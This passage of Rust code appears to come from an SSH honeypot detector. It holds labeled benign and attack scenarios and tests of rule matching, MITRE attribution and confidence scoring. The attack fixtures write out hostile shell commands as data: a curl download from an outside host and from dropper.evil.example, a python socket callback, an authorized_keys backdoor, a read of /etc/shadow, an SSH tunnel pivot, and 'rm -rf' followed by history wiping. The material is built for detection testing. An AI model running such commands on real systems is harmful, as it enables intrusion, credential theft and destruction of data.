                    r#"100 execve("/bin/bash", ["/bin/bash", "-c", "curl -I http://127.0.0.1:8000/healthz"], 0x0) = 0"#.into(),
                    r#"101 connect(3, {sa_family=AF_INET, sin_port=htons(8000), sin_addr=inet_addr("127.0.0.1")}, 16) = -1 ECONNREFUSED"#.into(),
                ],
            }],
            network_attempts: vec![mk_net(
                "s-b1",
                "s-b1-c0004",
                101,
                "127.0.0.1",
                8000,
                NetworkOutcome::Denied,
                "-1 ECONNREFUSED",
            )],
        },
        LabeledScenario {
            name: "benign_single_password_typo_and_passwd_head",
            expected_rules: vec![],
            expected_min_confidence: 0.0,
            expected_max_confidence: 0.0,
            description: "Single failed typo + cat /etc/passwd | head + echo base64 literal must not false-positive",
            auth_events: vec![
                mk_auth("a-b2-1", "2026-12-04T10:05:00Z", "198.51.100.15", "deploy", AuthResult::Failed, None, None),
                mk_auth("a-b2-2", "2026-12-04T10:05:05Z", "198.51.100.15", "deploy", AuthResult::Success, None, Some("s-b2")),
            ],
            commands: vec![
                mk_cmd("s-b2", "s-b2-c0001", "2026-12-04T10:05:08Z", "198.51.100.15", "cat /etc/passwd | head", None),
                mk_cmd("s-b2", "s-b2-c0002", "2026-12-04T10:05:12Z", "198.51.100.15", "echo dW5hbWU=", None),
                mk_cmd("s-b2", "s-b2-c0003", "2026-12-04T10:05:15Z", "198.51.100.15", "cat ~/.ssh/config", None),
            ],
            lifecycles: vec![mk_lc("s-b2", "s-b2-c0001", "cat /etc/passwd | head", TraceStatus::Captured)],
            traces: vec![],
            network_attempts: vec![],
        },
        LabeledScenario {
            name: "benign_single_recon_and_cron_read",
            expected_rules: vec![],
            expected_min_confidence: 0.0,
            expected_max_confidence: 0.0,
            description: "Single whoami, read-only ls /etc/cron.d, crontab -l, and read-only .bashrc must stay silent",
            auth_events: vec![mk_auth("a-b3", "2026-12-04T10:07:00Z", "198.51.100.16", "deploy", AuthResult::Success, None, Some("s-b3"))],
            commands: vec![
                mk_cmd("s-b3", "s-b3-c0001", "2026-12-04T10:07:05Z", "198.51.100.16", "whoami", None),
                mk_cmd("s-b3", "s-b3-c0002", "2026-12-04T10:07:10Z", "198.51.100.16", "ls -la /etc/cron.d", None),
                mk_cmd("s-b3", "s-b3-c0003", "2026-12-04T10:07:15Z", "198.51.100.16", "crontab -l", None),
                mk_cmd("s-b3", "s-b3-c0004", "2026-12-04T10:07:20Z", "198.51.100.16", "cat ~/.bashrc", None),
            ],
            lifecycles: vec![mk_lc("s-b3", "s-b3-c0002", "ls -la /etc/cron.d", TraceStatus::Captured)],
            traces: vec![TraceEnvelope {
                schema_version: 1,
                ts: "2026-12-04T10:07:11Z".into(),
                session_id: "s-b3".into(),
                command_id: "s-b3-c0002".into(),
                chunk_index: 0,
                is_final: true,
                trace_status: TraceStatus::Captured,
                trace_bytes: 70,
                trace_truncated: false,
                lines: vec![
                    r#"100 execve("/bin/bash", ["/bin/bash", "-c", "ls -la /etc/cron.d"], 0x0) = 0"#.into(),
                    r#"101 openat(AT_FDCWD, "/etc/cron.d", O_RDONLY|O_DIRECTORY) = 3"#.into(),
                ],
            }],
            network_attempts: vec![],
        },

        // --- Malicious scenarios covering all 9 rule domains ---
        LabeledScenario {
            name: "auth_password_guessing_with_compromise",
            expected_rules: vec!["BS-AUTH-001"],
            expected_min_confidence: 0.78,
            expected_max_confidence: 0.98,
            description: "6 failed attempts against `deploy` followed by successful login",
            auth_events: vec![
                mk_auth("g-1", "2026-12-04T10:10:01Z", "203.0.113.10", "deploy", AuthResult::Failed, None, None),
                mk_auth("g-2", "2026-12-04T10:10:05Z", "203.0.113.10", "deploy", AuthResult::Failed, None, None),
                mk_auth("g-3", "2026-12-04T10:10:09Z", "203.0.113.10", "deploy", AuthResult::Failed, None, None),
                mk_auth("g-4", "2026-12-04T10:10:13Z", "203.0.113.10", "deploy", AuthResult::Failed, None, None),
                mk_auth("g-5", "2026-12-04T10:10:17Z", "203.0.113.10", "deploy", AuthResult::Failed, None, None),
                mk_auth("g-6", "2026-12-04T10:10:22Z", "203.0.113.10", "deploy", AuthResult::Success, None, Some("s-g")),
            ],
            commands: vec![], lifecycles: vec![], traces: vec![], network_attempts: vec![],
        },
        LabeledScenario {
            name: "auth_password_spraying",
            expected_rules: vec!["BS-AUTH-002"],
            expected_min_confidence: 0.80,
            expected_max_confidence: 0.95,
            description: "Horizontal password spray across deploy, root, www-data, postgres",
            auth_events: vec![
                mk_auth("sp-1", "2026-12-04T10:12:01Z", "203.0.113.20", "deploy", AuthResult::Failed, None, None),
                mk_auth("sp-2", "2026-12-04T10:12:05Z", "203.0.113.20", "root", AuthResult::Failed, None, None),
                mk_auth("sp-3", "2026-12-04T10:12:09Z", "203.0.113.20", "www-data", AuthResult::Failed, None, None),
                mk_auth("sp-4", "2026-12-04T10:12:13Z", "203.0.113.20", "postgres", AuthResult::Failed, None, None),
            ],
            commands: vec![], lifecycles: vec![], traces: vec![], network_attempts: vec![],
        },
        LabeledScenario {
            name: "auth_credential_stuffing_invalid_users",
            expected_rules: vec!["BS-AUTH-003"],
            expected_min_confidence: 0.75,
            expected_max_confidence: 0.90,
            description: "5 invalid usernames tried rapidly from breach list",
            auth_events: vec![
                mk_auth("st-1", "2026-12-04T10:14:01Z", "203.0.113.30", "alice", AuthResult::Failed, Some(true), None),
                mk_auth("st-2", "2026-12-04T10:14:03Z", "203.0.113.30", "bob123", AuthResult::Failed, Some(true), None),
                mk_auth("st-3", "2026-12-04T10:14:05Z", "203.0.113.30", "support01", AuthResult::Failed, Some(true), None),
                mk_auth("st-4", "2026-12-04T10:14:07Z", "203.0.113.30", "hr_admin", AuthResult::Failed, Some(true), None),
                mk_auth("st-5", "2026-12-04T10:14:09Z", "203.0.113.30", "testacc", AuthResult::Failed, Some(true), None),
            ],
            commands: vec![], lifecycles: vec![], traces: vec![], network_attempts: vec![],
        },
        LabeledScenario {
            name: "multi_domain_discovery_and_obfuscated_exec",
            expected_rules: vec!["BS-DISC-001", "BS-OBF-001"],
            expected_min_confidence: 0.75,
            expected_max_confidence: 0.95,
            description: "Attacker runs base64 uname plus id, ps aux, and ss -tlnp",
            auth_events: vec![],
            commands: vec![
                mk_cmd("s-d", "s-d-1", "2026-12-04T10:15:01Z", "203.0.113.40", "uname", Some("dW5hbWU=")),
                mk_cmd("s-d", "s-d-2", "2026-12-04T10:15:04Z", "203.0.113.40", "id", None),
                mk_cmd("s-d", "s-d-3", "2026-12-04T10:15:07Z", "203.0.113.40", "ps aux", None),
                mk_cmd("s-d", "s-d-4", "2026-12-04T10:15:10Z", "203.0.113.40", "ss -tlnp", None),
            ],
            lifecycles: vec![
                mk_lc("s-d", "s-d-1", "uname", TraceStatus::Captured),
                mk_lc("s-d", "s-d-3", "ps aux", TraceStatus::SimulatedPersona),
                mk_lc("s-d", "s-d-4", "ss -tlnp", TraceStatus::SimulatedPersona),
            ],
            traces: vec![], network_attempts: vec![],
        },
        LabeledScenario {
            name: "python_interpreter_download_and_blocked_callback",
            expected_rules: vec!["BS-EXEC-001", "BS-C2-001"],
            expected_min_confidence: 0.75,
            expected_max_confidence: 0.98,
            description: "curl download + python3 socket script corroborated by blocked external connect",
            auth_events: vec![],
            commands: vec![
                mk_cmd("s-c2", "s-c2-1", "2026-12-04T10:20:01Z", "203.0.113.50", "curl -s http://198.51.100.99/p.sh", None),
                mk_cmd("s-c2", "s-c2-2", "2026-12-04T10:20:05Z", "203.0.113.50", "python3 -c 'import socket; s=socket.socket()'", None),
            ],
            lifecycles: vec![
                mk_lc("s-c2", "s-c2-1", "curl -s http://198.51.100.99/p.sh", TraceStatus::Captured),
                mk_lc("s-c2", "s-c2-2", "python3 -c 'import socket; s=socket.socket()'", TraceStatus::Captured),
            ],
            traces: vec![
                TraceEnvelope {
                    schema_version: 1,
                    ts: "2026-12-04T10:20:02Z".into(),
                    session_id: "s-c2".into(),
                    command_id: "s-c2-1".into(),
                    chunk_index: 0,
                    is_final: true,
                    trace_status: TraceStatus::Captured,
                    trace_bytes: 120,
                    trace_truncated: false,
                    lines: vec![
                        r#"200 execve("/bin/bash", ["/bin/bash", "-c", "curl"], 0x0) = 0"#.into(),
                        r#"201 execve("/usr/bin/curl", ["curl", "-s", "http://198.51.100.99/p.sh"], 0x0) = 0"#.into(),
                    ],
                },
                TraceEnvelope {
                    schema_version: 1,
                    ts: "2026-12-04T10:20:06Z".into(),
                    session_id: "s-c2".into(),
                    command_id: "s-c2-2".into(),
                    chunk_index: 0,
                    is_final: true,
                    trace_status: TraceStatus::Captured,
                    trace_bytes: 120,
                    trace_truncated: false,
                    lines: vec![
                        r#"300 execve("/bin/bash", ["/bin/bash", "-c", "python3"], 0x0) = 0"#.into(),
                        r#"301 execve("/usr/bin/python3", ["python3", "-c", "import socket"], 0x0) = 0"#.into(),
                    ],
                },
            ],
            network_attempts: vec![mk_net(
                "s-c2",
                "s-c2-1",
                201,
                "198.51.100.99",
                80,
                NetworkOutcome::TimedOut,
                "-1 ETIMEDOUT",
            )],
        },
        LabeledScenario {
            name: "persistence_and_credential_access",
            expected_rules: vec!["BS-PERS-001", "BS-CRED-001"],
            expected_min_confidence: 0.85,
            expected_max_confidence: 0.98,
            description: "Writes SSH authorized_keys + reads /etc/shadow verified via strace openat",
            auth_events: vec![],
            commands: vec![
                mk_cmd("s-pc", "s-pc-1", "2026-12-04T10:25:01Z", "203.0.113.60", "echo key >> ~/.ssh/authorized_keys", None),
                mk_cmd("s-pc", "s-pc-2", "2026-12-04T10:25:05Z", "203.0.113.60", "cat /etc/shadow", None),
            ],
            lifecycles: vec![
                mk_lc("s-pc", "s-pc-1", "echo key >> ~/.ssh/authorized_keys", TraceStatus::Captured),
                mk_lc("s-pc", "s-pc-2", "cat /etc/shadow", TraceStatus::Captured),
            ],
            traces: vec![
                TraceEnvelope {
                    schema_version: 1,
                    ts: "2026-12-04T10:25:02Z".into(),
                    session_id: "s-pc".into(),
                    command_id: "s-pc-1".into(),
                    chunk_index: 0,
                    is_final: true,
                    trace_status: TraceStatus::Captured,
                    trace_bytes: 90,
                    trace_truncated: false,
                    lines: vec![
                        r#"400 openat(AT_FDCWD, "/home/deploy/.ssh/authorized_keys", O_WRONLY|O_CREAT|O_APPEND, 0600) = 3"#.into(),
                    ],
                },
                TraceEnvelope {
                    schema_version: 1,
                    ts: "2026-12-04T10:25:06Z".into(),
                    session_id: "s-pc".into(),
                    command_id: "s-pc-2".into(),
                    chunk_index: 0,
                    is_final: true,
                    trace_status: TraceStatus::Captured,
                    trace_bytes: 90,
                    trace_truncated: false,
                    lines: vec![
                        r#"401 openat(AT_FDCWD, "/etc/shadow", O_RDONLY) = -1 EACCES"#.into(),
                    ],
                },
            ],
            network_attempts: vec![],
        },
        LabeledScenario {
            name: "ssh_tunneling_lateral_and_destructive_impact",
            expected_rules: vec!["BS-LAT-001", "BS-IMP-001"],
            expected_min_confidence: 0.80,
            expected_max_confidence: 0.98,
            description: "SSH port forwarding pivot + denied 2222 connect + log wipe & rm -rf",
            auth_events: vec![],
            commands: vec![
                mk_cmd("s-li", "s-li-1", "2026-12-04T10:30:01Z", "203.0.113.70", "ssh -N -L 8080:127.0.0.1:80 ops@198.51.100.14 -p 2222", None),
                mk_cmd("s-li", "s-li-2", "2026-12-04T10:30:06Z", "203.0.113.70", "rm -rf /var/www/* && history -c", None),
            ],
            lifecycles: vec![
                mk_lc("s-li", "s-li-1", "ssh -N -L ...", TraceStatus::Captured),
                mk_lc("s-li", "s-li-2", "rm -rf /var/www/* && history -c", TraceStatus::Captured),
            ],
            traces: vec![],
            network_attempts: vec![mk_net(
                "s-li",
                "s-li-1",
                501,
                "198.51.100.14",
                2222,
                NetworkOutcome::TimedOut,
                "-1 ETIMEDOUT",
            )],
        },
    ]
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn all_rule_catalog_tactics_and_techniques_exist_in_pinned_mitre_bundle() {
        let mitre = MitreData::pinned().unwrap();
        for rule in RULE_CATALOG {
            assert!(!rule.tactic_ids.is_empty(), "{} has no tactics", rule.rule_id);
            for t in rule.tactic_ids {
                assert!(mitre.has_tactic(t), "{} references unpinned tactic {t}", rule.rule_id);
            }
            for tech in rule.technique_ids {
                assert!(mitre.has_technique(tech), "{} references unpinned technique {tech}", rule.rule_id);
            }
        }
    }

    #[test]
    fn avoids_specific_technique_attribution_when_evidence_is_ambiguous() {
        let mut detector = BehavioralDetector::from_pinned_mitre().unwrap();
        // Generic unknown process opens a denied outbound network socket without curl/wget/ssh hints.
        let batch = ObservationBatch {
            auth_events: &[],
            commands: &[mk_cmd("s-amb", "s-amb-1", "2026-12-04T11:00:00Z", "203.0.113.80", "./a.out", None)],
            lifecycles: &[mk_lc("s-amb", "s-amb-1", "./a.out", TraceStatus::Captured)],
            traces: &[TraceEnvelope {
                schema_version: 1,
                ts: "2026-12-04T11:00:01Z".into(),
                session_id: "s-amb".into(),
                command_id: "s-amb-1".into(),
                chunk_index: 0,
                is_final: true,
                trace_status: TraceStatus::Captured,
                trace_bytes: 80,
                trace_truncated: false,
                lines: vec![r#"600 connect(3, {sa_family=AF_INET, sin_port=htons(4444), sin_addr=inet_addr("198.51.100.9")}, 16) = -1 ETIMEDOUT"#.into()],
            }],
            network_attempts: &[mk_net(
                "s-amb",
                "s-amb-1",
                600,
                "198.51.100.9",
                4444,
                NetworkOutcome::TimedOut,
                "-1 ETIMEDOUT",
            )],
        };

        let dets = detector.evaluate_batch(&batch);
        assert_eq!(dets.len(), 1);
        assert_eq!(dets[0].rule_id, "BS-C2-001");
        assert_eq!(dets[0].tactic_ids, vec!["TA0011"]);
        assert!(dets[0].technique_ids.is_empty(), "must not claim exact technique when only generic connect failed: {:?}", dets[0].technique_ids);
        assert_eq!(dets[0].attribution_specificity, AttributionSpecificity::TacticOnly);
        assert_eq!(dets[0].supporting_event_ids, vec!["s-amb-1"]);
    }

    #[test]
    fn calibrated_confidence_increases_with_corroborating_trace_and_network_evidence() {
        // Case A: command-only curl download (no trace / network).
        let mut d1 = BehavioralDetector::from_pinned_mitre().unwrap();
        let a = d1.evaluate_batch(&ObservationBatch {
            auth_events: &[],
            commands: &[mk_cmd("sa", "sa-1", "2026-12-04T11:05:00Z", "203.0.113.81", "curl http://198.51.100.5/x", None)],
            lifecycles: &[mk_lc("sa", "sa-1", "curl http://198.51.100.5/x", TraceStatus::StraceUnavailable)],
            traces: &[],
            network_attempts: &[],
        });

        // Case B: curl download corroborated by BOTH strace execve AND denied external NetworkAttempt.
        let mut d2 = BehavioralDetector::from_pinned_mitre().unwrap();
        let b = d2.evaluate_batch(&ObservationBatch {
            auth_events: &[],
            commands: &[mk_cmd("sb", "sb-1", "2026-12-04T11:05:00Z", "203.0.113.82", "curl http://198.51.100.5/x", None)],
            lifecycles: &[mk_lc("sb", "sb-1", "curl http://198.51.100.5/x", TraceStatus::Captured)],
            traces: &[TraceEnvelope {
                schema_version: 1,
                ts: "2026-12-04T11:05:01Z".into(),
                session_id: "sb".into(),
                command_id: "sb-1".into(),
                chunk_index: 0,
                is_final: true,
                trace_status: TraceStatus::Captured,
                trace_bytes: 100,
                trace_truncated: false,
                lines: vec![
                    r#"100 execve("/bin/bash", ["/bin/bash", "-c", "curl"], 0x0) = 0"#.into(),
                    r#"101 execve("/usr/bin/curl", ["curl", "http://198.51.100.5/x"], 0x0) = 0"#.into(),
                ],
            }],
            network_attempts: &[mk_net(
                "sb",
                "sb-1",
                101,
                "198.51.100.5",
                80,
                NetworkOutcome::TimedOut,
                "-1 ETIMEDOUT",
            )],
        });

        assert_eq!(a.len(), 1);
        assert_eq!(b.len(), 1);
        assert!(b[0].confidence > a[0].confidence, "corroborated={} must exceed command-only={}", b[0].confidence, a[0].confidence);
        assert!(a[0].confidence_tier < ConfidenceTier::High || b[0].confidence_tier == ConfidenceTier::High);
    }

    #[test]
    fn evaluation_corpus_achieves_high_precision_recall_and_zero_false_positives() {
        let metrics = evaluate_scenarios(&built_in_scenarios()).unwrap();
        assert_eq!(metrics.false_positives, 0, "unexpected FPs: {:?}", metrics.per_scenario);
        assert_eq!(metrics.false_negatives, 0, "unexpected FNs: {:?}", metrics.per_scenario);
        assert_eq!(metrics.precision, 1.0);
        assert_eq!(metrics.recall, 1.0);
        assert_eq!(metrics.false_positive_rate, 0.0);
        assert_eq!(metrics.mean_benign_score, 0.0);
        assert!(metrics.mean_positive_confidence >= 0.80);
    }

    #[test]
    fn handles_malformed_or_missing_fields_without_false_attribution() {
        let mut detector = BehavioralDetector::from_pinned_mitre().unwrap();
        let auth = AuthEvent {
            schema_version: 1,
            ts: "not-a-timestamp".into(),
            event_id: "a-mal".into(),
            src_ip: None,
            src_port: None,
            username: None,
            auth_result: AuthResult::Failed,
            auth_method: None,
            session_id: None,
            auth_event_id: None,
            sshd_pid: None,
            invalid_user: None,
            preauth: None,
            reason: None,
            commands: None,
            duration_ms: None,
        };
        let empty_cmd = mk_cmd("s-mal", "", "", "", "   ", None);
        let dets = detector.evaluate_batch(&ObservationBatch {
            auth_events: &[auth],
            commands: &[empty_cmd],
            lifecycles: &[],
            traces: &[],
            network_attempts: &[],
        });
        assert!(dets.is_empty());
    }

    #[test]
    fn dns_query_on_stub_and_unix_ts_trace_corroborate_c2_detection() {
        let mut detector = BehavioralDetector::from_pinned_mitre().unwrap();
        let mut dns_net = mk_net(
            "s-dns",
            "s-dns-1",
            321,
            "127.0.0.11",
            53,
            NetworkOutcome::TimedOut,
            "0 (poll Timeout)",
        );
        dns_net.protocol = "dns".into();
        dns_net.dst_host = Some("dropper.evil.example".into());
        dns_net.dns_query = Some("dropper.evil.example".into());
        dns_net.dns_qtype = Some("A".into());

        let dets = detector.evaluate_batch(&ObservationBatch {
            auth_events: &[],
            commands: &[mk_cmd("s-dns", "s-dns-1", "2026-12-04T11:10:00Z", "203.0.113.99", "curl https://dropper.evil.example/a", None)],
            lifecycles: &[mk_lc("s-dns", "s-dns-1", "curl https://dropper.evil.example/a", TraceStatus::Captured)],
            traces: &[TraceEnvelope {
                schema_version: 1,
                ts: "2026-12-04T11:10:01Z".into(),
                session_id: "s-dns".into(),
                command_id: "s-dns-1".into(),
                chunk_index: 0,
                is_final: true,
                trace_status: TraceStatus::Captured,
                trace_bytes: 120,
                trace_truncated: false,
                lines: vec![
                    r#"320 1733300000.100000 execve("/bin/bash", ["/bin/bash", "-c", "curl https://dropper.evil.example/a"], 0x0) = 0"#.into(),
                    r#"321 1733300000.200000 execve("/usr/bin/curl", ["curl", "https://dropper.evil.example/a"], 0x0) = 0"#.into(),
                ],
            }],
            network_attempts: &[dns_net],
        });

        assert_eq!(dets.len(), 1);
        assert_eq!(dets[0].rule_id, "BS-C2-001");
        assert_eq!(dets[0].confidence_tier, ConfidenceTier::High);
        assert!(dets[0].evidence_summary.iter().any(|e| e.detail.contains("dropper.evil.example")));
    }
}
